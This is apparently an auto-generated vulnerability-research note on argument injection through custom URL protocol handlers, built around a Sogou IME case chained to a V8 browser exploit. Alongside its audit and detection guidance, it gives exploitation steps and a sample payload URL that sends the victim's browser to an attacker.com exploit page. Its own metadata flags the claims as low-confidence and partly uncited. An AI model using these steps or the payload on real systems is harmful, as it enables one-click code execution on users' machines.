---
agent: vuln
version: 1
updated: '2026-11-05'
last_confirmed: '2026-11-05'
sources: 1
claims: 49
single_source_claims: 32
uncited_claims: 17
confidence: low
from_proposal: 20261105-104055.json
---

# Custom Protocol Handler Argument Injection and Exploitation

## When it applies
- Auditing desktop applications with custom URL protocol handlers (registered URL schemes in OS)
- Investigating one-click RCE vulnerabilities delivered via links (web pages, emails, messaging apps)
- Reviewing how URL query parameters flow from OS handler registration to launched processes
- Hunting for trust boundaries where user-controlled URL data becomes command-line arguments

## Root cause pattern
Applications register custom protocol schemes (e.g., `sgbiz:`, `steam:`, `zoom:`) that the OS invokes when the user clicks a specially crafted URL. The handler executable parses the URL and launches child processes with parameters derived from the URL. If query parameters are passed to command-line arguments without validation, an attacker can inject arbitrary arguments, control application behavior, or trigger secondary vulnerabilities in the launched process. [a44134da0f07029e-vuln]

The Sogou IME case shows a three-stage chain:
1. **Protocol handler argument injection**: `sgbiz:` handler validates `module` parameter but passes `param` unsanitized to launched executable's command line
2. **Unrestricted navigation in launched process**: Launched executable accepts `-url` parameter and navigates embedded browser to attacker-controlled URL without validation
3. **Exploitable embedded browser**: Ancient sandboxless CEF/Chromium instance with disabled security features provides trivial exploitation environment [a44134da0f07029e-vuln]

## Investigation path

### Finding vulnerable protocol handlers
1. **Enumerate custom protocol schemes**: On Windows, search `HKEY_CLASSES_ROOT` for keys with `URL Protocol` value. On macOS, check `/Applications/*.app/Contents/Info.plist` for `CFBundleURLTypes`. On Linux, check `.desktop` files in `/usr/share/applications` and `~/.local/share/applications` for `x-scheme-handler/` MIME types. [a44134da0f07029e-vuln]
2. **Identify handler executables**: For each protocol, trace to the executable invoked by the OS. On Windows, check the `shell\open\command` registry key under the protocol name. [a44134da0f07029e-vuln]
3. **Trace URL parameters to process creation**: Reverse engineer the handler executable to see how URL query parameters are parsed and used. Search for `CreateProcess`, `ShellExecute`, `exec`, `system`, `spawn` calls and trace back to see if any part of the command line comes from URL data. [a44134da0f07029e-vuln]
4. **Check for partial validation**: Look for cases where one parameter is validated (e.g., path traversal checks on `module`) but another parameter (`param`, `url`, `data`) is passed unsanitized. The Sogou case validated `module` thoroughly but ignored `param`. [a44134da0f07029e-vuln]

### Exploiting argument injection
5. **Craft injection payloads**: Build test URLs with injected arguments: `protocol://host?param=-malicious-flag%20-another-flag%20value`. URL-encode special characters. Test whether injected arguments reach the launched process. [a44134da0f07029e-vuln]
6. **Identify exploitable flags**: Review the launched executable's command-line options. Look for flags that load URLs (`-url`, `-open`, `-navigate`), execute code (`-eval`, `-script`), load plugins (`-plugin`, `-extension`), or change security settings (`-disable-web-security`, `-no-sandbox`). [a44134da0f07029e-vuln]
7. **Build exploitation chain**: If the launched process has additional vulnerabilities (embedded browser, file processing, plugin loading), chain the argument injection with those vulnerabilities. The Sogou case chained to CEF navigation → CVE-2021-38003 V8 exploit. [a44134da0f07029e-vuln]

### Embedded browser audit (common secondary target)
8. **Identify embedded browser version**: If the launched process embeds a browser (CEF, Electron, WebView2, WebKit), extract the browser version from DLL metadata (libcef.dll, chrome.dll), PE resources, or application logs. [a44134da0f07029e-vuln]
9. **Check browser age and patch status**: Calculate the age of the browser version. If >6 months old, it's likely vulnerable to known CVEs. For CEF, ~60 major Chromium versions were released in 6 years (Sogou used Chromium 80 from March 2020). [a44134da0f07029e-vuln]
10. **Audit security settings**: Look for `CefSettings.no_sandbox`, command-line switches like `--disable-web-security`, `--allow-file-access-from-files`, `--disable-site-isolation`. Check whether same-origin policy, renderer sandbox, and site isolation are enabled. [a44134da0f07029e-vuln]
11. **Test exploitation**: If browser is old and sandboxless, test known V8/Blink CVEs. Sogou case used CVE-2021-38003 (V8 type confusion in JSON.stringify), but any post-release RCE CVE would work. [a44134da0f07029e-vuln]

### Reproducing the full chain
12. **Build delivery mechanism**: Create a web page or document with the malicious protocol URL. Test that clicking the link invokes the handler as expected. [a44134da0f07029e-vuln]
13. **Confirm code execution**: Host the exploit page (for embedded browser stage) and confirm that the full chain achieves code execution. Sogou case: click `sgbiz:` URL → biz_helper.exe launches SGMyInput.exe with injected args → CEF navigates to exploit page → CVE-2021-38003 shellcode → URLDownloadToFileA → DLL sideload. [a44134da0f07029e-vuln]

## Variant hypotheses
- **Other parameters in the same handler**: If `param` is injectable, check all other query parameters accepted by the handler (`url`, `data`, `file`, `command`, etc.). [a44134da0f07029e-vuln]
- **Sibling protocol handlers in the same application**: If one handler is vulnerable, check all other custom protocols registered by the application. Applications often reuse handler code patterns. [a44134da0f07029e-vuln]
- **Other applications with custom protocols**: Enumerate all installed applications' custom protocols and test each for argument injection. Common targets: messaging apps (Slack, Discord, Zoom), game launchers (Steam, Epic), VPN clients, IDEs, media players. [a44134da0f07029e-vuln]
- **Cross-application exploitation**: Some protocol handlers launch other applications (e.g., `mailto:` launches mail client). If the intermediary handler is vulnerable, it can be chained to exploit the final application. [a44134da0f07029e-vuln]
- **Embedded browser siblings**: If one application has an ancient embedded browser, check other products from the same vendor. Input Method Editors (IMEs), chat clients, game launchers, document viewers, and productivity tools commonly embed browsers for ads, help content, or login flows. [a44134da0f07029e-vuln]

## Detection ideas
- **Heuristic for malicious protocol URLs**: Alert on navigation to custom protocol URLs (`<scheme>:`) with unusually long query parameters, suspicious flags (`-url`, `-disable-security`, `-no-sandbox`), or URL-encoded command injection patterns (`%20`, `%2D`, `%00`). [a44134da0f07029e-vuln]
- **Behavioral detection for launched processes**: Monitor protocol handler executables for suspicious child processes: browsers navigating to external URLs, download utilities (curl, wget, URLDownloadToFileA), or processes launched with injected arguments not seen in benign usage. [a44134da0f07029e-vuln]
- **Embedded browser telemetry**: Track CEF/Electron version and security settings in deployed applications. Alert on browsers >6 months old or with `no_sandbox=true` or `disable-web-security` switches. [a44134da0f07029e-vuln]
- **File system monitoring**: Alert on writes to sensitive locations (DLL directories, LaunchAgents, Startup folders) by processes launched via protocol handlers. The Sogou chain wrote 7z.exe and trojanized 7z.dll to C:\Users\Public\Documents\. [a44134da0f07029e-vuln]

## Pitfalls
- **Validation of one parameter doesn't protect others**: Applications often validate security-sensitive parameters (file paths, module names) but ignore "data" or "argument" parameters. Always check **all** parameters. [a44134da0f07029e-vuln]
- **Argument injection is not the same as command injection**: Argument injection controls flags passed to a legitimate binary, not shell metacharacters. Look for flags that change behavior, not shell escape sequences. [a44134da0f07029e-vuln]
- **User interaction is still a vulnerability**: "Requires user to click a link" does not make this low severity. One-click RCE via protocol handlers is a common phishing and watering-hole vector. [a44134da0f07029e-vuln]
- **Sandboxless embedded browsers are not "just outdated software"**: Developers often choose to disable sandboxing for compatibility or simplicity. This is a design flaw, not just a patching failure. [a44134da0f07029e-vuln]

## Code review checklist
When auditing protocol handlers:
1. Locate handler registration (registry keys, Info.plist, .desktop files) and identify the executable
2. Trace all URL query parameters from parse to use
3. For each parameter, verify it's validated before being passed to command-line arguments, file paths, or web navigation
4. Check for command-line flags in the launched process that accept URLs, scripts, or disable security features
5. If an embedded browser is used, verify version, sandbox status, and security switches
6. Test with crafted URLs containing injected arguments, path traversal, and URL-encoded payloads

## Real-world example: Sogou Input Method sgbiz: handler (CVE-2026-51990)
Sogou Input Method (hundreds of millions of users) registered `sgbiz:` protocol handled by `biz_helper.exe`. The `module` parameter was validated for path traversal, but `param` was passed unsanitized to the command line of the launched executable. Attackers crafted URLs like:
```
sgbiz://open?module=SGMyInput&param=-page%3Dskincenter%20-url%3Dhttp://attacker.com/exploit.html
```
This launched `sgmyinput.exe -page=skincenter -url=http://attacker.com/exploit.html`, which navigated a CEF webview (Chromium 80 from 2020, sandboxless, web security disabled) to the attacker's exploit page. The exploit page triggered CVE-2021-38003 (V8 type confusion), ran shellcode that downloaded 7z.exe and trojanized 7z.dll, and triggered DLL sideloading for GRAYRABBIT backdoor. UNC3569 exploited this in the wild. [a44134da0f07029e-vuln]

**Attack surface**: Any context where a user clicks or is redirected to a `sgbiz:` URL—phishing emails, malicious websites, messaging apps, documents with hyperlinks. [a44134da0f07029e-vuln]

**Exploitation**: One-click RCE from unauthenticated remote attacker. Reliable exploitation required only that the user have Sogou IME installed and click a link. [a44134da0f07029e-vuln]

## Takeaways
- To find protocol handler argument injection: enumerate all custom URL schemes on target systems, trace query parameters to `CreateProcess`/`exec` calls, check if any parameter reaches command-line without validation. The `module` may be validated while `param` is not. [a44134da0f07029e-vuln]
- When auditing embedded browsers, check three trust boundaries: (1) can attacker control the URL navigated to? (2) is the browser version current? (3) is the renderer sandbox enabled and is web security enforced? Failure at any boundary enables exploitation. [a44134da0f07029e-vuln]
- Ancient embedded Chromium instances (>1 year old) in widely deployed software are high-value targets. To find them: enumerate popular desktop apps, extract CEF/Electron version from DLL metadata, calculate age. If sandboxless, any post-release V8 CVE is one-click RCE. [a44134da0f07029e-vuln]
- DLL sideloading via legitimate binaries (7z.exe, WinRAR.exe, installer stubs) is effective for post-exploitation. Look for Windows binaries that load DLLs by name from their own directory without full path. [a44134da0f07029e-vuln]
- When triaging alerts from legitimate signed processes, check if they have custom protocol handlers (search registry or filesystem for URL Protocol / x-scheme-handler). Craft test URLs with edge-case parameters and trace execution to see if input reaches CreateProcess unsanitized. [a44134da0f07029e-vuln]

## Open questions
- What is the full distribution of custom protocol handlers across typical Windows/macOS/Linux desktop installations?
- Are there automated tools to enumerate and test protocol handlers at scale?
- How common is embedded browser sandboxing in real-world desktop applications?
- Did the Sogou patch fix only the specific `param` injection, or did it refactor the entire handler to validate all parameters?
- Are there other IME applications with similar protocol handler vulnerabilities?

## Sources
- a44134da0f07029e-vuln: https://www.gendigital.com/blog/insights/research/one-click-backdoor-sogou (Gen Threat Labs: CVE-2026-51990, sgbiz: protocol handler argument injection in Sogou Input Method, chained to CVE-2021-38003 V8 exploit in sandboxless Chromium 80, exploited by UNC3569 for GRAYRABBIT deployment)